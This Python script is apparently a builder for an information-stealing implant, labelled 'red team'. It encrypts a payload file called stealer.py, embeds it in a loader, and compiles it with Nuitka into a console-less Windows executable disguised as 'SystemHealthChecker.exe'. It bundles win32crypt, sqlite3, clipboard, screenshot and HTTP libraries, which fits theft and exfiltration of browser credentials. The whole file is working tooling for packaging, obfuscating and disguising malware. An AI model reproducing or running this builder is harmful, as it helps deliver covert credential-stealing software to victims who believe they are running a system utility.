import os
import base64
import subprocess
import sys
FERNET_KEY = "YOUR_FERNET_KEY_HERE"
OUTPUT_EXE_NAME = "SystemHealthChecker.exe"
ICON_FILE = "icon.ico"
LOADER_TEMPLATE = "loader.py"
PAYLOAD_FILE = "stealer.py"
CONFIG_FILE = "config.encrypted"

def build():
    print("=" * 60)
    print("RED TEAM IMPLANT BUILDER")
    print("=" * 60)
    if FERNET_KEY == "YOUR_FERNET_KEY_HERE":
        print("\n[!] ERROR: You must set FERNET_KEY in build.py")
        print("    Run config.py first to generate the key.")
        return False
    for f in [LOADER_TEMPLATE, PAYLOAD_FILE, CONFIG_FILE, ICON_FILE]:
        if not os.path.exists(f):
            print(f"\n[!] ERROR: Required file not found: {f}")
            return False
    print("\n[1/4] Encrypting payload...")
    with open(PAYLOAD_FILE, 'r', encoding='utf-8') as f:
        payload_code = f.read()
    from cryptography.fernet import Fernet
    fernet = Fernet(FERNET_KEY.encode())
    encrypted_payload = fernet.encrypt(payload_code.encode('utf-8'))
    encrypted_payload_b64 = base64.b64encode(encrypted_payload).decode('utf-8')
    print("    Payload encrypted successfully")
    print("\n[2/4] Embedding encrypted config...")
    with open(CONFIG_FILE, 'rb') as f:
        encrypted_config = f.read()
    encrypted_config_b64 = base64.b64encode(encrypted_config).decode('utf-8')
    print("    Config embedded successfully")
    print("\n[3/4] Generating final loader...")
    with open(LOADER_TEMPLATE, 'r', encoding='utf-8') as f:
        loader_template = f.read()
    final_loader_code = loader_template.replace(
        'FERNET_KEY_BASE64 = "BASE64_ENCODED_KEY_FROM_CONFIG_PY"',
        f'FERNET_KEY_BASE64 = "{base64.b64encode(FERNET_KEY.encode()).decode("utf-8")}"'
    ).replace(
        'ENCRYPTED_PAYLOAD_B64 = """BASE64_ENCODED_ENCRYPTED_STEALER_PY"""',
        f'ENCRYPTED_PAYLOAD_B64 = """{encrypted_payload_b64}"""'
    ).replace(
        'ENCRYPTED_CONFIG_B64 = """BASE64_ENCODED_CONFIG_ENCRYPTED"""',
        f'ENCRYPTED_CONFIG_B64 = """{encrypted_config_b64}"""'
    )
    final_loader_path = "loader_final.py"
    with open(final_loader_path, 'w', encoding='utf-8') as f:
        f.write(final_loader_code)
    print("    Final loader generated")
    print("\n[4/4] Compiling with Nuitka...")
    nuitka_cmd = [
        sys.executable, "-m", "nuitka",
        "--standalone",
        "--onefile",
        "--windows-disable-console",
        f"--windows-icon-from-ico={ICON_FILE}",
        "--assume-yes-for-downloads",
        f"--output-filename={OUTPUT_EXE_NAME}",
        "--include-package=sqlite3",
        "--include-package=win32crypt",
        "--include-package=cryptography",
        "--include-package=psutil",
        "--include-package=pyperclip",
        "--include-package=requests",
        "--include-package=PIL",
        "--include-package=psutil",
        final_loader_path
    ]
    try:
        result = subprocess.run(
            nuitka_cmd,
            check=True,
            capture_output=True,
            text=True
        )
        print(result.stdout)
        print("\n" + "=" * 60)
        print(f"[+] BUILD SUCCESSFUL!")
        print(f"[+] Output: {OUTPUT_EXE_NAME}")
        print("=" * 60)
    except subprocess.CalledProcessError as e:
        print("\n[!] BUILD FAILED!")
        print(f"STDOUT: {e.stdout}")
        print(f"STDERR: {e.stderr}")
        return False
    finally:
        if os.path.exists(final_loader_path):
            os.remove(final_loader_path)
    return True

def check_dependencies():
    print("\n[+] Checking dependencies...")
    try:
        subprocess.run([sys.executable, "-m", "nuitka", "--version"], capture_output=True)
        print("    Nuitka: OK")
    except:
        print("    [!] Nuitka not installed. Run: pip install nuitka")
        return False
    try:
        import win32crypt
        print("    pywin32: OK")
    except:
        print("    [!] pywin32 not installed. Run: pip install pywin32")
        return False
    return True

if __name__ == "__main__":
    if check_dependencies():
        build()
